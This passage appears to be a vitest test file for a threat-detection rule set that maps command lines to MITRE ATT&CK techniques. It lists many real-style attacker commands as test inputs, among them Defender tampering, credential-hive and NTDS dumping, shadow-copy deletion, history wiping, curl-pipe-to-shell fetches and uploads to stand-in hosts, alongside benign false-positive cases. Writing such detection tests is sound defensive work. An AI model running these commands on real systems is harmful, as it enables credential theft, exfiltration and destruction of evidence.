import { describe, it, expect } from "vitest";
import { expectLinearScan } from "../helpers/growth.js";
import { onePassRegex } from "../../src/analysis/onePassRegex.js";
import {
  STRONG_CMD,
  STRONG_CMD_WRITTEN,
  SUSP_CMD,
  SUSP_CMD_WRITTEN,
  TRADECRAFT_RULES,
  tradecraftSignal,
} from "../../src/analysis/tradecraftRules.js";
import { reconTechniques, webUploadPattern } from "../../src/analysis/reconTechniques.js";

// Each case is a real (or representative) command line drawn from the DFIR Report corpus.
const sig = (cmd: string, image = "") => tradecraftSignal(image, cmd);

describe("tradecraftRules — strong (High) attacker tradecraft", () => {
  it("flags Microsoft Defender tampering as T1562.001", () => {
    for (const cmd of [
      "powershell Set-MpPreference -DisableRealtimeMonitoring $true",
      "Set-MpPreference -DisableBehaviorMonitoring 1 -AsJob",
      'Add-MpPreference -ExclusionPath "C:\\Windows\\Temp"',
      "powershell.exe Uninstall-WindowsFeature -Name Windows-Defender-GUI",
      "net stop WinDefend",
      'REG ADD "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f',
    ]) {
      const r = sig(cmd);
      expect(r?.weight, cmd).toBe("strong");
      expect(r?.mitre, cmd).toContain("T1562.001");
    }
  });

  it("flags BYOVD AV-killer drivers", () => {
    expect(sig("", "C:\\Windows\\Temp\\rwdrv.sys")?.weight).toBe("strong");
    expect(sig("", "C:\\Users\\Public\\hlpdrv.sys")?.mitre).toContain("T1562.001");
    expect(sig("WinRing0x64.sys", "")?.weight).toBe("strong");
  });

  it("flags a save of the SAM hive like the SECURITY and SYSTEM hives (#4161)", () => {
    for (const cmd of [
      "reg save HKLM\\SAM out.hiv",
      "reg.exe save HKLM\\SAM out.hiv",
      '"C:\\Windows\\System32\\reg.exe" save hklm\\sam out.hiv',
      "reg.exe save HKEY_LOCAL_MACHINE\\SAM out.hiv",
      "reg.exe save HKLM\\SECURITY out.hiv",
    ]) {
      expect(sig(cmd), cmd).toEqual({ weight: "strong", mitre: ["T1003.002"] });
    }
    expect(sig("reg.exe save HKLM\\SOFTWARE out.hiv")).toBeNull();
    expect(sig("reg.exe query HKLM\\SAM")).toBeNull();
  });

  it("flags LSA / UAC policy tampering with the right technique", () => {
    expect(
      sig("reg add HKLM\\SYSTEM\\CurrentControlSet\\Control\\LSA /v RunAsPPL /t REG_DWORD /d 0 /f")?.mitre,
    ).toContain("T1562.001");
    expect(sig("reg add ...WDigest /v UseLogonCredential /t REG_DWORD /d 1")?.mitre).toContain("T1003.001");
    expect(sig("reg add ...System /v EnableLUA /t REG_DWORD /d 0 /f")?.mitre).toContain("T1548.002");
    expect(sig("reg add hkcu\\software\\classes\\ms-settings\\shell\\open\\command")?.mitre).toContain(
      "T1548.002",
    );
  });

  it("flags credential dumping beyond isSuspiciousCmd's coverage", () => {
    expect(sig('mimikatz "lsadump::dcsync /domain:corp /user:admin"')?.mitre).toContain("T1003.006");
    expect(sig("secretsdump.py corp/admin@10.0.0.1")?.mitre).toContain("T1003.006");
    expect(sig("nxc smb 10.0.0.1 -u u -p p --ntds")?.mitre).toContain("T1003");
    expect(sig("nxc smb 10.0.0.1 -u u -p p -M lsassy")?.mitre).toContain("T1003");
    expect(sig("reg.exe save hklm\\security c:\\ProgramData\\security.save")?.mitre).toContain("T1003.002");
    expect(sig("reg.exe save hklm\\system c:\\ProgramData\\system.save")?.mitre).toContain("T1003.002");
    expect(
      sig('psql.exe -U postgres --csv -d VeeamBackup -w -c "SELECT user_name,password FROM credentials"')
        ?.mitre,
    ).toContain("T1555");
    expect(sig("Rubeus.exe kerberoast")?.mitre).toContain("T1558.003");
    expect(sig('New-MailboxExportRequest -Mailbox "admin" -FilePath "\\\\srv\\c$\\x.aspx"')?.mitre).toContain(
      "T1114.002",
    );
    expect(sig("lazagne.exe all")?.mitre).toContain("T1555");
  });

  it("flags recovery inhibition (T1490) — incl. the vssadmin.exe form STRONG_CMD missed", () => {
    // vssadmin.exe delete shadows — the `.exe` form STRONG_CMD's `vssadmin\s+delete` did not match.
    const v = sig("vssadmin.exe delete shadows /all /quiet");
    expect(v?.weight).toBe("strong");
    expect(v?.mitre).toContain("T1490");
    expect(sig("C:\\Windows\\System32\\vssadmin.exe delete shadows /all /quiet")?.mitre).toContain("T1490");
    expect(sig("wmic shadowcopy delete /all")?.mitre).toContain("T1490");
    expect(sig('powershell "Get-WmiObject Win32_Shadowcopy | Remove-WmiObject"')?.mitre).toContain("T1490");
    expect(sig("bcdedit /set {default} recoveryenabled No")?.mitre).toContain("T1490");
    expect(sig("bcdedit /set {default} bootstatuspolicy ignoreallfailures")?.mitre).toContain("T1490");
    expect(sig("bcdedit /set {default} safeboot network")?.mitre).toContain("T1490");
    expect(sig("wbadmin delete systemstatebackup -keepVersions:0")?.mitre).toContain("T1490");
    expect(sig("Get-VM | where { $_.Name -ne 'VM01' } | Stop-VM -Force")?.mitre).toContain("T1490");
  });

  it("flags ransomware encryptor invocation (T1486) without colliding with PowerShell -enc", () => {
    expect(sig("C:\\ProgramData\\msidxsvc.exe --enc --path D:\\ClientData")?.mitre).toContain("T1486");
    expect(sig("locker.exe -p=G:\\ -n=15")?.mitre).toContain("T1486");
    expect(sig("win.exe -n=2 netonly")?.mitre).toContain("T1486");
    // single-dash -enc is PowerShell EncodedCommand, NOT a ransomware flag — must not be T1486
    expect(sig("powershell.exe -nop -enc SQBFAFgA")?.mitre ?? []).not.toContain("T1486");
  });

  it("flags tunneling, Impacket lateral movement and cloud exfil", () => {
    expect(sig("ssh root@193.242.184.150 -R *:10400 -p22")?.mitre).toContain("T1572");
    expect(
      sig("plink.exe -N -T -R 0.0.0.0:1251:127.0.0.1:3389 1.2.3.4 -P 22 -no-antispoof")?.mitre,
    ).toContain("T1572");
    expect(sig("ssh -N -D 1080 user@host")?.mitre).toContain("T1090");
    expect(sig("wmic /node:10.0.0.5 process call create 'cmd.exe /c x.bat'")?.mitre).toContain("T1047");
    expect(sig("cmd.exe /Q /c whoami 1> \\\\127.0.0.1\\ADMIN$\\__1700000000 2>&1")?.mitre).toContain("T1047");
    expect(sig('rclone.exe copy "\\\\SRV\\Shares" mega:DATA -q --ignore-existing')?.mitre).toContain(
      "T1567.002",
    );
    expect(sig("restic.exe -r rest:http://1.2.3.4:8000/ backup C:\\data")?.mitre).toContain("T1567.002");
  });

  it("flags web-client file upload as exfiltration (T1041) but not a plain download", () => {
    expect(
      sig(
        "powershell.exe -nop -w hidden -c Invoke-RestMethod -Uri https://mft.brightparcel.io/u/inbox -Method Put -InFile C:\\Windows\\Temp\\rb.zip",
      )?.mitre,
    ).toContain("T1041");
    expect(sig("iwr -Uri https://x.tld/api -Method Post -Body $json")?.mitre).toContain("T1041");
    expect(sig("curl -T loot.zip https://x.tld/upload")?.mitre).toContain("T1041");
    // plain download / GET must NOT be graded as exfil
    expect(sig("Invoke-RestMethod -Uri https://api.internal/status")?.mitre ?? []).not.toContain("T1041");
    expect(sig("iwr https://example.com/tool.exe -OutFile tool.exe")?.mitre ?? []).not.toContain("T1041");
  });

  it("flags ANY robocopy/xcopy invocation as strong T1074.001, even routine-looking backup usage", () => {
    // The real halcyon-insider-usb exfil staging — must be strong.
    expect(
      sig(
        "Robocopy.exe \\\\FS-01\\Engineering\\Projects\\TX-940 C:\\Windows\\Temp\\dfsr_stage\\TX-940 /E /Z /R:1 /W:1 /NP",
      )?.weight,
    ).toBe("strong");
    expect(sig("xcopy.exe C:\\Windows\\Temp\\dfsr_stage\\q2_rollup.7z E:\\ /Y")?.mitre).toContain(
      "T1074.001",
    );
    // A routine-looking SYSTEM/admin backup job — deliberately ALSO strong (no argument distinguishes
    // it from theft); the analyst is expected to suppress recurring legitimate use via false-positive
    // marking + "mark similar" instead of the rule guessing intent from arguments.
    expect(
      sig("Robocopy.exe D:\\Shares\\Engineering D:\\VeeamRepo\\Engineering /MIR /R:1 /W:1")?.weight,
    ).toBe("strong");
    expect(
      sig('xcopy.exe "C:\\Users\\helen.osei\\Documents\\Board\\Q2-Review.pptx" E:\\ /Y')?.mitre,
    ).toContain("T1074.001");
    // Bare image name alone (no arguments) still flags.
    expect(sig("", "C:\\Windows\\System32\\Robocopy.exe")?.weight).toBe("strong");
    expect(sig("C:\\Windows\\System32\\xcopy.exe", "")?.weight).toBe("strong");
  });

  it("flags AnyDesk/RustDesk unattended setup as strong, bare presence as weak", () => {
    expect(sig("anydesk.exe --install C:\\ProgramData\\AnyDesk --start-with-win --silent")?.weight).toBe(
      "strong",
    );
    expect(sig("echo pw | anydesk.exe --set-password")?.weight).toBe("strong");
    const bare = sig("C:\\Program Files (x86)\\AnyDesk\\AnyDesk.exe");
    expect(bare?.weight).toBe("weak");
    expect(bare?.mitre).toContain("T1219");
  });
});

describe("tradecraftRules — Huntress Rapid Response corpus additions", () => {
  it("flags registry-based Defender/firewall service disable (Start=4), distinct from net/sc stop", () => {
    expect(
      sig('reg add "HKLM\\SYSTEM\\CurrentControlSet\\Services\\mpssvc" /v Start /t REG_DWORD /d 4 /f')?.mitre,
    ).toContain("T1562.001");
    expect(sig("SystemSettingsAdminFlows.exe Defender DisableEnhancedNotifications 1")?.mitre).toContain(
      "T1562.001",
    );
  });

  it("flags msiexec remote silent install and curl|bash fetch-execute", () => {
    const r = sig("cmd.exe /c msiexec /q /i http://4.216.93.211:5981/RuntimeBroker.msi");
    expect(r?.weight).toBe("strong");
    expect(r?.mitre).toEqual(expect.arrayContaining(["T1105", "T1218.007"]));
    expect(sig("curl -s hxxp://keep.camdvr.org:8000/d5.sh | bash")?.mitre).toEqual(
      expect.arrayContaining(["T1105", "T1059.004"]),
    );
    expect(sig("wget -qO- http://x.tld/i.sh | sudo sh")?.mitre).toContain("T1105");
  });

  it("flags NTDS.dit exfil via wbadmin backup and manual browser-credential-file copy", () => {
    expect(
      sig(
        "wbadmin.exe start backup -backuptarget:\\\\127.0.0.1\\C$\\ProgramData\\ -include:C:\\windows\\NTDS\\ntds.dit -quiet",
      )?.mitre,
    ).toContain("T1003.003");
    expect(
      sig(
        'copy "C:\\Users\\bob\\AppData\\Local\\Microsoft\\Edge\\User Data\\Default\\Login Data" C:\\Windows\\Temp\\',
      )?.mitre,
    ).toContain("T1555.003");
  });

  it("flags persistence: malicious sc-created service, hidden account, privileged-group add, chattr +i, bulk EventLog wipe", () => {
    expect(
      sig('sc create windowDefenSrv binPath= "c:\\users\\public\\86.dat windowDefenSrv" start= auto')?.mitre,
    ).toContain("T1543.003");
    expect(
      sig(
        'reg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\SpecialAccounts\\UserList" /v backup_da /d 0 /f',
      )?.mitre,
    ).toContain("T1564.002");
    expect(sig('net group "Domain Admins" azuresync /add')?.mitre).toContain("T1098.007");
    expect(sig("net localgroup Administrators evilacct /add")?.mitre).toContain("T1098.007");
    expect(sig("chattr +i /usr/bin/sshd-agent")?.mitre).toContain("T1222.002");
    expect(
      sig(
        "powershell.exe [System.Diagnostics.Eventing.Reader.EventLogSession]::GlobalSession.ClearLog($_.LogName)",
      )?.mitre,
    ).toContain("T1070.001");
  });

  it("flags a privileged-group add in the quoted, .exe, net1 and full-path forms Sysmon records", () => {
    for (const cmd of [
      'net group "Domain Admins" newadmin /add /domain',
      '"net" group "Domain Admins" newadmin /add /domain',
      'net.exe group "Domain Admins" newadmin /add /domain',
      'net1 group "Domain Admins" newadmin /add /domain',
      'C:\\Windows\\system32\\net1 group "Domain Admins" newadmin /add /domain',
      "net1.exe localgroup Administrators newadmin /add",
      '"C:\\Windows\\System32\\net.exe" group "Domain Admins" newadmin /add /domain',
    ]) {
      const s = sig(cmd);
      expect(s?.weight, cmd).toBe("strong");
      expect(s?.mitre, cmd).toContain("T1098.007");
    }
  });

  it("does not flag group enumeration, account creation, or commands that merely start with net", () => {
    for (const cmd of [
      'net group "Domain Admins" /domain',
      'net1 group "Domain Admins" /domain',
      "net user newadmin newpass /domain /add",
      'netsh advfirewall set allprofiles state off & echo "Domain Admins" /add',
      'network group "Domain Admins" newadmin /add',
    ]) {
      expect(sig(cmd)?.mitre ?? [], cmd).not.toContain("T1098.007");
    }
  });

  it("flags the QEMU SSH-backdoor persistence/tunnel primitive", () => {
    expect(sig("qemu-system-x86_64.exe -m 512 -nic user,hostfwd=tcp::22022-:22")?.mitre).toContain("T1572");
  });

  it("flags OOB-callback / BitTorrent-DHT / Cloudflare-Workers infrastructure as weak C2", () => {
    expect(sig("iwr -Uri http://webhook.site/abc123 -Body $r -Method Put")?.mitre).toContain("T1071.001");
    expect(sig("powershell Invoke-WebRequest -Uri http://x.oastify.com/y")?.mitre).toContain("T1071.001");
    expect(sig("auth.qgtxtebl.workers.dev")?.mitre).toContain("T1572");
    expect(sig("connecting to router.bittorrent.com for DHT bootstrap")?.mitre).toContain("T1090");
  });

  it("flags Elastic-Cloud-ingest exfil and InternetExplorer.Application COM proxy execution", () => {
    expect(
      sig(
        "Invoke-RestMethod -Uri https://my-deployment.es.us-east-1.aws.elastic-cloud.com:9243/_bulk -Method Post -Body $data",
      )?.mitre,
    ).toContain("T1041");
    expect(sig('$ie = New-Object -ComObject "InternetExplorer.Application"')?.mitre).toContain("T1559.001");
  });

  it("folds Akira's -dellog flag into the ransomware-encryptor rule", () => {
    expect(sig("w.exe -n=3 -p=X:\\ -dellog")?.mitre).toContain("T1486");
  });
});

describe("tradecraftRules — weak (Medium) dual-use tooling", () => {
  it("grades RMM, C2-framework names, ngrok/cloudflared as weak", () => {
    expect(sig("C:\\Windows\\Temp\\SplashtopStreamer3500.exe")?.weight).toBe("weak");
    expect(sig("netsupport client32.ini")?.mitre).toContain("T1219");
    expect(sig("ngrok tcp 3389")?.mitre).toContain("T1572");
    expect(sig("cloudflared.exe tunnel run")?.mitre).toContain("T1572");
    expect(sig("rundll32 C:\\PerfLogs\\beacon64.dll, StartW # cobalt strike")?.weight).toBe("weak");
    expect(sig("certipy find -u user@corp -p pw")?.mitre).toContain("T1068");
  });
});

describe("tradecraftRules — scripted FTP / BITS upload exfil (#2090)", () => {
  it("grades scripted ftp -s: and bitsadmin /upload as weak T1041", () => {
    const f = sig("ftp.exe -v -s:ftp.txt", "ftp.exe");
    expect(f?.weight).toBe("weak");
    expect(f?.mitre).toContain("T1041");
    expect(sig("bitsadmin /transfer j /upload https://x.example/u C:\\a.7z")?.mitre).toContain("T1041");
  });

  it("does not flag interactive ftp", () => {
    expect(sig("ftp.exe 203.0.113.9", "ftp.exe")?.mitre ?? []).not.toContain("T1041");
  });
});

describe("tradecraftRules — access-token manipulation and coercion privilege escalation", () => {
  it("flags WinPwn's Add-Type AdjPriv token helper as strong T1134.001", () => {
    for (const cmd of [
      "Add-Type -MemberDefinition $signature -Name AdjPriv -Namespace AdjPri",
      "Add-Type -TypeDefinition $Advapi32 -Name Native -MemberDefinition AdjustTokenPrivileges",
      "iex (new-object net.webclient).downloadstring('http://x/WinPwn.ps1'); WinPwn -noninteractive",
    ]) {
      const r = sig(cmd);
      expect(r?.weight, cmd).toBe("strong");
      expect(r?.mitre, cmd).toContain("T1134.001");
    }
  });

  it("grades a bare escalation privilege name as weak, and leaves backup privileges alone", () => {
    const r = sig("$null = Enable-Privilege SeImpersonatePrivilege");
    expect(r?.weight).toBe("weak");
    expect(r?.mitre).toContain("T1134.001");
    // SeBackupPrivilege / SeRestorePrivilege are deliberately absent: backup software enables them.
    expect(sig("Enable-Privilege SeBackupPrivilege")).toBeNull();
  });

  it("flags RogueWinRM and the Potato family as strong T1068 / T1134.002", () => {
    for (const cmd of [
      'C:\\Users\\IEUser\\Tools\\PrivEsc\\RogueWinRM.exe -p C:\\Windows\\System32\\cmd.exe -a "/c whoami"',
      "JuicyPotato.exe -l 1337 -p c:\\windows\\system32\\cmd.exe -t *",
      'GodPotato -cmd "cmd /c whoami"',
      "PrintSpoofer.exe -i -c cmd",
    ]) {
      const r = sig(cmd);
      expect(r?.weight, cmd).toBe("strong");
      expect(r?.mitre, cmd).toContain("T1068");
      expect(r?.mitre, cmd).toContain("T1134.002");
    }
  });
});

describe("tradecraftRules — false-positive guards (must NOT flag benign admin activity)", () => {
  it("does not flag routine commands", () => {
    for (const cmd of [
      "ipconfig /all",
      "net stop spooler",
      "net stop wuauserv",
      "ssh admin@jumpbox", // plain SSH login, no -R/-D
      "scp file.txt user@host:/tmp/",
      "C:\\Program Files\\PostgreSQL\\15\\bin\\psql.exe -U app -d appdb -c 'SELECT * FROM orders'",
      "rclone version", // no copy/sync/remote
      "reg save HKLM\\SOFTWARE backup.hiv", // SOFTWARE hive, not SAM/SECURITY/SYSTEM
      "powershell Get-MpComputerStatus", // AV status read (discovery, not disable)
      "wbadmin start backup -backuptarget:E:", // legitimate backup
      "sc query WinDefend", // status query, not stop/config
      "bcdedit /enum",
      "tar -czf backup.tgz /data",
      "msiexec /i C:\\Installers\\app.msi /qn", // local install, no remote URL
      "curl -s https://example.com/README.md", // plain fetch, no pipe-to-shell
      'sc create MyLegitSvc binPath= "C:\\Program Files\\App\\svc.exe"', // not staged in a user-writable dir
      "net localgroup Backup-Operators bob /add", // not a privileged group
      "reg add HKLM\\SOFTWARE\\Contoso\\App /v Setting /d 1 /f",
      "chmod 750 /usr/bin/sshd-agent", // permission change, not immutable flag
      "Get-WinEvent -LogName Security -MaxEvents 10", // reading logs, not clearing them
      "qemu-system-x86_64.exe -m 2048 -hda disk.img", // normal VM boot, no hostfwd backdoor
      "Invoke-RestMethod -Uri https://api.contoso.com/status", // plain API GET, not upload/exfil
      "Add-Type -AssemblyName System.Windows.Forms", // ordinary .NET type load, not the token API
      "winrm quickconfig -q", // configuring WinRM is not RogueWinRM
    ]) {
      expect(sig(cmd), cmd).toBeNull();
    }
  });
});

describe("reconTechniques — new discovery patterns from the corpus", () => {
  it("tags domain-trust, AD-recon tooling, scanners, AV and share discovery", () => {
    expect(reconTechniques("nltest.exe", "nltest /domain_trusts /all_trusts")).toContain("T1482");
    expect(reconTechniques("af.exe", "af.exe -gcb -sc trustdmp")).toEqual(
      expect.arrayContaining(["T1482", "T1087.002"]),
    );
    expect(reconTechniques("sharphound.exe", "sharphound.exe -c all")).toContain("T1087.002");
    expect(reconTechniques("netscan.exe", "netscan.exe /range")).toContain("T1046");
    expect(
      reconTechniques(
        "wmic.exe",
        "WMIC /Namespace:\\\\root\\SecurityCenter2 Path AntiVirusProduct Get displayName",
      ),
    ).toContain("T1518.001");
    expect(reconTechniques("powershell.exe", "Invoke-ShareFinder -CheckShareAccess")).toContain("T1135");
  });
});

// ─────────────────────── Linux / Unix tradecraft ───────────────────────
// Gap found on the EvidenceForge veridia-breach benchmark: the whole DB-01 half of the intrusion
// (read .env → mysqldump → gzip staging → curl exfil → truncate bash_history) graded Info via the
// ECAR path and was demoted to the analyst-only super-timeline, i.e. invisible to AI synthesis.
// bashHistoryImport's own CMD_RULES already graded these Medium, so the SAME command scored
// differently depending on which importer saw it. These rules close that divergence.
describe("tradecraftRules — Linux/Unix attacker tradecraft", () => {
  it("flags bulk database dumps as collection (T1005)", () => {
    for (const cmd of [
      "mysqldump -u veridia_app -pveridia-db-p455 veridia_prod customers payment_methods > /tmp/export-4291.sql",
      "mysqldump",
      "pg_dump -Fc appdb > /tmp/app.dump",
      "pg_dumpall -U postgres",
      "mongodump --db prod --out /tmp/m",
    ]) {
      const r = sig(cmd);
      expect(r, cmd).not.toBeNull();
      expect(r?.mitre, cmd).toContain("T1005");
    }
  });

  it("flags shell-history destruction as indicator removal (T1070.003)", () => {
    for (const cmd of [
      "truncate -s 0 ~/.bash_history",
      "rm -f ~/.bash_history",
      "cat /dev/null > ~/.bash_history",
      "> /home/deploy/.bash_history",
      "history -c",
      "unset HISTFILE",
      "ln -s /dev/null ~/.bash_history",
    ]) {
      const r = sig(cmd);
      expect(r?.weight, cmd).toBe("strong");
      expect(r?.mitre, cmd).toContain("T1070.003");
    }
  });

  it("grades a long rm/redirect cleanup chain without catastrophic backtracking (#3861)", () => {
    const chain = Array.from({ length: 200 }, (_, i) => `rm -f /tmp/.x${i} > /dev/null 2>&1`).join("; ");
    const rmRun = "rm ".repeat(1400);
    for (const cmd of [chain, rmRun]) {
      const started = Date.now();
      const r = tradecraftSignal("/bin/sh", cmd);
      expect(Date.now() - started, `${cmd.length} chars`).toBeLessThan(500);
      expect(r?.mitre ?? [], `${cmd.length} chars`).not.toContain("T1070.003");
    }
    const started = Date.now();
    const hit = tradecraftSignal("/bin/sh", `${chain}; rm -f ~/.bash_history`);
    expect(Date.now() - started).toBeLessThan(500);
    expect(hit?.weight).toBe("strong");
    expect(hit?.mitre).toContain("T1070.003");
  });

  it("flags reads of credential-bearing files as unsecured credentials (T1552.001)", () => {
    for (const cmd of [
      "cat /opt/veridia-app/.env",
      "less /srv/app/.env",
      "cat /home/devuser/.ssh/id_rsa",
      "cat ~/.my.cnf",
      "cat ~/.aws/credentials",
      "cat /home/deploy/.pgpass",
    ]) {
      const r = sig(cmd);
      expect(r, cmd).not.toBeNull();
      expect(r?.mitre, cmd).toContain("T1552.001");
    }
  });

  it("flags archiving of a database dump or /tmp staging path (T1560.001)", () => {
    for (const cmd of [
      "gzip -9 /tmp/export-4291.sql",
      "tar czf /tmp/out.tar.gz /tmp/export-4291.sql",
      "zip -r /tmp/data.zip /tmp/dump",
      "xz /tmp/export.sql",
    ]) {
      const r = sig(cmd);
      expect(r, cmd).not.toBeNull();
      expect(r?.mitre, cmd).toContain("T1560.001");
    }
  });

  // Gap found on the EvidenceForge northpeak-insider-codetheft benchmark: the insider's staging
  // archive (`tar czf /home/<user>/bk-0514.tgz -C /home/<user>/src .`) and the post-exfil cleanup
  // (`rm -rf .../src .../bk-0514.tgz /tmp/repos.txt`) matched NOTHING — the archive rule above is
  // scoped to .sql//tmp, and the T1070.003 rule only covers shell-history targets. Both graded Info,
  // were demoted to the analyst-only super-timeline, and so the "archive then upload then delete"
  // spine of a no-malware insider theft was invisible to synthesis. Windows already grades the
  // equivalent staging primitive (robocopy/xcopy) unconditionally; Linux had no counterpart.
  it("flags archiving INTO a user home directory as staging (T1560.001)", () => {
    for (const cmd of [
      "tar czf /home/arjun.mehta/bk-0514.tgz -C /home/arjun.mehta/src .",
      "tar -czf ~/staging.tar.gz ~/src",
      "zip -r /Users/dana/out.zip /Users/dana/work",
      "gzip -9 /home/deploy/customers.csv",
      "7z a /home/svc/archive.7z /srv/data",
    ]) {
      const r = sig(cmd);
      expect(r, cmd).not.toBeNull();
      expect(r?.mitre, cmd).toContain("T1560.001");
    }
  });

  it("flags deletion of an archive/dump artifact as indicator removal (T1070.004)", () => {
    for (const cmd of [
      "rm -rf /home/arjun.mehta/src /home/arjun.mehta/bk-0514.tgz /tmp/repos.txt",
      "rm -f /tmp/export-4291.sql",
      "rm /var/tmp/staging.tar.gz",
      "rm -rf /opt/out.zip",
    ]) {
      const r = sig(cmd);
      expect(r, cmd).not.toBeNull();
      expect(r?.mitre, cmd).toContain("T1070.004");
    }
  });

  it("does not fire on ordinary Linux administration", () => {
    for (const cmd of [
      "ls -la /var/backups/",
      "uname -a",
      "id",
      "hostname -f",
      "systemctl status nginx",
      "gzip /var/log/nginx/access.log.1", // log rotation, not staging
      "tar czf /backups/etc-$(date +%F).tar.gz /etc",
      "cat /etc/hostname",
      "vim /opt/app/config.yaml",
      // Backup jobs READ a home directory but write outside it — the destination is what marks
      // staging, so a home-dir SOURCE must stay quiet or every nightly backup becomes a finding.
      "tar czf /backups/home-nightly.tgz /home/dana",
      "rsync -a /home/dana/ /mnt/backup/dana/",
      "rm -rf /home/dana/project/node_modules", // ordinary dev cleanup, no archive/dump artifact
      "rm -f /var/log/syslog.1.gz", // log rotation, not staged-archive cleanup
    ]) {
      expect(sig(cmd), cmd).toBeNull();
    }
  });
});

describe("tradecraftRules — log clearing, backup deletion and journal deletion in any spelling (#4193)", () => {
  const SYS = "C:\\Windows\\System32\\";
  const ACTS: [program: string, args: string, technique: string][] = [
    ["wevtutil", "cl Security", "T1070.001"],
    ["wevtutil", "clear-log Security", "T1070.001"],
    ["wbadmin", "delete backup -keepVersions:0 -quiet", "T1490"],
    ["fsutil", "usn deletejournal /d C:", "T1070"],
  ];

  it.each(ACTS)("grades `%s %s` strong with %s alone, however the program is named", (prog, args, id) => {
    for (const cmd of [
      `${prog} ${args}`,
      `${prog}.exe ${args}`,
      `${prog}.exe  ${args}`,
      `${SYS}${prog}.exe ${args}`,
      `"${SYS}${prog}.exe" ${args}`,
      `& '${SYS}${prog}.exe' ${args}`,
      `cmd.exe /c "${prog}.exe ${args}"`,
    ]) {
      expect(sig(cmd), cmd).toEqual({ weight: "strong", mitre: [id] });
    }
  });

  it("leaves the ordinary uses of the same programs alone", () => {
    for (const cmd of [
      "wevtutil.exe el",
      "wevtutil.exe qe System /c:5 /f:text",
      "wevtutil.exe gl Security",
      "wevtutil.exe sl Security /ms:1073741824",
      "wevtutil.exe im C:\\Setup\\provider.man",
      "wevtutil.exe epl Security C:\\Logs\\security.evtx",
      "wbadmin.exe get versions",
      "wbadmin.exe start backup -backupTarget:E: -include:C: -quiet",
      "wbadmin.exe start systemstatebackup -backupTarget:E:",
      "fsutil.exe usn queryjournal C:",
      "fsutil.exe usn createjournal m=1000 a=100 C:",
      "fsutil.exe behavior query DisableLastAccess",
      "Write-Host 'wbadmin failed to delete backup set'",
    ]) {
      expect(sig(cmd), cmd).toBeNull();
    }
  });
});

describe("tradecraftRules — dual-use commands in any spelling of the program name (#4203)", () => {
  const SYS = "C:\\Windows\\System32\\";
  const spellings = (prog: string, args: string) => [
    `${prog} ${args}`,
    `${prog}.exe ${args}`,
    `${prog}.exe  ${args}`,
    `${SYS}${prog}.exe ${args}`,
    `"${SYS}${prog}.exe" ${args}`,
    `& '${SYS}${prog}.exe' ${args}`,
    `cmd.exe /c "${prog}.exe ${args}"`,
  ];

  it.each([
    ["net", "stop MSSQLSERVER", "weak", "T1489"],
    ["net1", "stop VeeamBackupSvc /y", "weak", "T1489"],
    ["cmdkey", "/list", "weak", "T1555"],
    ["setspn", "-Q */*", "weak", "T1558.003"],
    ["net", "localgroup administrators svc-example /add", "strong", "T1098.007"],
  ])("grades `%s %s` %s with %s alone, however the program is named", (prog, args, weight, id) => {
    for (const cmd of spellings(prog, args)) expect(sig(cmd), cmd).toEqual({ weight, mitre: [id] });
  });

  it("marks an added Run key as suspicious however reg is named", () => {
    const key = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run";
    for (const cmd of spellings("reg", `add ${key} /v Updater /d C:\\Tools\\a.exe /f`))
      expect(SUSP_CMD.test(cmd), cmd).toBe(true);
    for (const args of [`query ${key}`, `delete ${key} /v Updater /f`, "add HKCU\\Software\\Example /v A /f"])
      for (const cmd of spellings("reg", args)) expect(SUSP_CMD.test(cmd), cmd).toBe(false);
  });

  it("leaves the ordinary uses of the same programs alone", () => {
    for (const [prog, args] of [
      ["net", "stop spooler"],
      ["net", "start VeeamBackupSvc"],
      ["net", "use Z: \\\\fs01.example.test\\share"],
      ["cmdkey", "/delete:fs01.example.test"],
    ])
      for (const cmd of spellings(prog, args)) expect(sig(cmd), cmd).toBeNull();
  });
});

// Log clearing, backup, journal and shadow-copy deletion started through Start-Process, where the
// program name and the action are two separate arguments (#4213).
describe("tradecraftRules — recovery and log destruction through Start-Process (#4213)", () => {
  const SYS = "C:\\Windows\\System32\\";
  const ACTS: [program: string, words: string[], technique: string][] = [
    ["wevtutil", ["cl", "Security"], "T1070.001"],
    ["wbadmin", ["delete", "backup", "-quiet"], "T1490"],
    ["fsutil", ["usn", "deletejournal", "/d", "C:"], "T1070"],
    ["vssadmin", ["delete", "shadows", "/all"], "T1490"],
    ["bcdedit", ["/set", "{default}", "recoveryenabled", "no"], "T1490"],
  ];

  it.each(ACTS)("grades %s %j strong with %s alone", (prog, words, id) => {
    const args = words.join(" ");
    const list = words.map((w) => `'${w}'`);
    for (const cmd of [
      `Start-Process ${prog} -ArgumentList '${args}'`,
      `Start-Process ${prog}.exe -ArgumentList "${args}"`,
      `Start-Process -FilePath '${SYS}${prog}.exe' -WindowStyle Hidden -Wait -ArgumentList '${args}'`,
      `Start-Process ${prog}.exe -Verb RunAs -Args '${args}'`,
      `Start-Process ${prog}.exe -ArgumentList ${list.join(",")}`,
      `Start-Process ${prog}.exe -ArgumentList @(${list.join(", ")})`,
      `Start-Process ${prog}.exe '${args}'`,
    ])
      expect(sig(cmd), cmd).toEqual({ weight: "strong", mitre: [id] });
  });

  it("needs the action to belong to the same command", () => {
    for (const cmd of [
      "Start-Process wevtutil.exe -ArgumentList 'qe Security /c:5'",
      "Start-Process wevtutil.exe -ArgumentList 'epl','Security','C:\\Logs\\s.evtx'",
      "Start-Process wbadmin.exe -ArgumentList 'start','backup'",
      "Start-Process fsutil.exe -ArgumentList 'usn','queryjournal','C:'",
      "Start-Process vssadmin.exe -ArgumentList 'list','shadows'",
      "Start-Process bcdedit.exe -ArgumentList '/enum'",
      "wevtutil gl Security -a 'cl'",
      "Start-Process wevtutil.exe -Wait; Start-Example -ArgumentList 'cl'",
      "Start-Process wevtutil.exe -Wait | Start-Example -ArgumentList 'cl'",
      "Start-Process wevtutil.exe -Wait\nStart-Example -ArgumentList 'cl'",
      "Write-Host 'wevtutil can clear logs'",
    ])
      expect(sig(cmd), cmd).toBeNull();
  });

  it.each([
    ["wevtutil", "cl Security"],
    ["wbadmin", "delete backup"],
    ["fsutil", "usn deletejournal"],
  ])("reads a long line that repeats %s in linear time", (prog, args) => {
    const rules = TRADECRAFT_RULES.filter((rule) => rule.re.test(`${prog} ${args}`));
    expect(rules).toHaveLength(1);
    const run = (n: number) => rules[0].re.test(`${prog} -Arg `.repeat(n));
